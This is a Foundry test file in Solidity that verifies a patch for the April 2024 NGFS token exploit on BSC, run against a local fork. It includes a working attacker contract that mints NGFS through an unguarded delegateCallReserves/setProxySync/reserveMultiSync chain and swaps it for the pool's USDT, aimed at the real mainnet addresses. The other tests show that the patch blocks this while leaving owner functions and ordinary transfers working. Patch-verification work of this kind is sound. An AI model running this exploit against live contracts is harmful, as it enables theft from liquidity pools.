// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the NGFS (FENGSHOU) exploit (BSC, April 2024).
//
// The fix (patch/fix.diff): delegateCallReserves() carries the token's existing `onlyOwner`
// modifier, so only the owner can hand out the `_uniswapV2Proxy` role that starts the
// proxy -> library -> reserveMultiSync() chain. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/NGFSToken.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-04-NGFS_exp --match-path test/NGFS_patch.sol -vv

interface IPancakeFactoryP {
    function getPair(address, address) external view returns (address);
}

interface IPancakeRouterP {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface INGFSTokenP {
    function delegateCallReserves() external;
    function setProxySync(address) external;
    function reserveMultiSync(address, uint256) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
    function startTradeBlock() external view returns (uint256);
    function owner() external view returns (address);
    function isFeeWhiteList(address) external view returns (bool);
}

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

address constant PANCAKE_FACTORY = 0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73;
address constant PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant NGFS_TOKEN = 0xa608985f5b40CDf6862bEC775207f84280a91E3A;
address constant USDT_TOKEN = 0x55d398326f99059fF775485246999027B3197955;

/// The DeFiHackLabs attack from test/NGFS_exp.sol (run inline in that test contract),
/// moved into its own contract so it can run against both versions. Same calls, same
/// constants (it is the same code as the Playground's synthetic NGFSDrain).
contract NGFSAttacker {
    function run() external {
        address pair = IPancakeFactoryP(PANCAKE_FACTORY).getPair(NGFS_TOKEN, USDT_TOKEN);
        INGFSTokenP(NGFS_TOKEN).delegateCallReserves();
        INGFSTokenP(NGFS_TOKEN).setProxySync(address(this));

        uint256 balance = INGFSTokenP(NGFS_TOKEN).balanceOf(pair);
        INGFSTokenP(NGFS_TOKEN).reserveMultiSync(address(this), balance);

        uint256 amount = INGFSTokenP(NGFS_TOKEN).balanceOf(address(this));
        INGFSTokenP(NGFS_TOKEN).approve(PANCAKE_ROUTER, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = NGFS_TOKEN;
        path[1] = USDT_TOKEN;

        uint256 deadline = 1_714_043_885;
        IPancakeRouterP(PANCAKE_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, address(this), deadline
        );
    }
}

contract NGFSPatchTest is Test {
    uint256 constant BLOCKNUM_TO_FORK_FROM = 38_167_372;
    string constant PATCHED_RUNTIME = "patch/runtime/0xa608985f5b40cdf6862bec775207f84280a91e3a.hex";
    bytes32 constant SALT = keccak256("NGFS_patch");

    INGFSTokenP constant ngfs = INGFSTokenP(NGFS_TOKEN);
    IERC20P constant usdt = IERC20P(USDT_TOKEN);
    address pair;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", BLOCKNUM_TO_FORK_FROM);
        pair = IPancakeFactoryP(PANCAKE_FACTORY).getPair(NGFS_TOKEN, USDT_TOKEN);
        vm.label(NGFS_TOKEN, "NGFSToken");
        vm.label(USDT_TOKEN, "USDT");
        vm.label(pair, "NGFS/USDT pair");
        vm.label(PANCAKE_ROUTER, "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(NGFS_TOKEN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attacker mints NGFS for free and drains the pool's USDT.
    function test_vulnerable_mintAndDrainPool() public {
        uint256 pairUsdtBefore = usdt.balanceOf(pair);
        NGFSAttacker attacker = new NGFSAttacker{salt: SALT}();
        attacker.run();
        uint256 profit = usdt.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT lost", pairUsdtBefore - usdt.balanceOf(pair), 18);
        assertGt(profit, 95_000 ether, "vulnerable NGFS should be drainable");
    }

    /// The patched token: the same attack reverts at delegateCallReserves() and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = usdt.balanceOf(pair);
        uint256 pairNgfsBefore = ngfs.balanceOf(pair);
        uint256 supplyBefore = ngfs.totalSupply();

        NGFSAttacker attacker = new NGFSAttacker{salt: SALT}();
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair USDT kept", usdt.balanceOf(pair), 18);
        emit log_named_decimal_uint("patched: attacker NGFS", ngfs.balanceOf(address(attacker)), 18);
        assertEq(usdt.balanceOf(pair), pairUsdtBefore, "pool USDT not drained");
        assertEq(ngfs.balanceOf(pair), pairNgfsBefore, "pool NGFS unchanged");
        assertEq(ngfs.balanceOf(address(attacker)), 0, "no NGFS minted to the attacker");
        assertEq(usdt.balanceOf(address(attacker)), 0, "attacker gains no USDT");
        assertEq(ngfs.totalSupply(), supplyBefore, "supply unchanged");

        // The role chain cannot be started from any other address either.
        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        ngfs.delegateCallReserves();
    }

    /// The owner-gated path still works. At the fork block ownership was already renounced
    /// (owner() == address(0)), so on the deployed token the patch leaves the proxy role
    /// unclaimable. To show the gate itself, the test installs an owner (Ownable `_owner`,
    /// slot 0): that owner can assign the proxy role and the proxy can set the library,
    /// while a stranger still cannot.
    function test_patched_ownerStillAssignsProxy() public {
        _applyPatch();
        assertEq(ngfs.owner(), address(0), "ownership renounced at the fork block");

        address owner = makeAddr("owner");
        address keeper = makeAddr("keeper");
        bytes32 slot0 = vm.load(NGFS_TOKEN, bytes32(0));
        vm.store(NGFS_TOKEN, bytes32(0), bytes32((uint256(slot0) >> 160 << 160) | uint256(uint160(owner))));
        assertEq(ngfs.owner(), owner);

        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        ngfs.delegateCallReserves();

        vm.prank(owner);
        ngfs.delegateCallReserves();

        // The owner is now the proxy; it points the library at its keeper.
        vm.prank(owner);
        ngfs.setProxySync(keeper);
        assertTrue(ngfs.isFeeWhiteList(keeper), "setProxySync ran for the owner-assigned proxy");

        // A stranger still cannot act as the proxy.
        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("ERC20: uniswapPrivileges"));
        ngfs.setProxySync(makeAddr("stranger"));
    }

    /// Ordinary token use is untouched: transfer and approve/transferFrom between holders.
    /// (Buying from the pair is not used here: at the fork block trading had not been opened
    /// for ordinary addresses, `startTradeBlock == 0`, on the original code as well.)
    function test_patched_transfersStillWork() public {
        _applyPatch();
        assertEq(ngfs.startTradeBlock(), 0, "trading not yet opened for ordinary addresses");
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        uint256 supplyBefore = ngfs.totalSupply();
        deal(NGFS_TOKEN, alice, 1_000 ether);

        vm.prank(alice);
        ngfs.transfer(bob, 400 ether);
        assertEq(ngfs.balanceOf(bob), 400 ether, "bob received 400 NGFS");
        assertEq(ngfs.balanceOf(alice), 600 ether, "alice debited");

        vm.prank(alice);
        ngfs.approve(carol, 250 ether);
        vm.prank(carol);
        ngfs.transferFrom(alice, carol, 250 ether);
        assertEq(ngfs.balanceOf(carol), 250 ether, "carol pulled 250 NGFS");
        assertEq(ngfs.balanceOf(alice), 350 ether, "alice debited again");
        assertEq(ngfs.allowance(alice, carol), 0, "allowance spent");
        assertEq(ngfs.totalSupply(), supplyBefore, "transfers do not change supply");
        emit log_named_decimal_uint("patched: bob NGFS", ngfs.balanceOf(bob), 18);
        emit log_named_decimal_uint("patched: carol NGFS", ngfs.balanceOf(carol), 18);
    }
}
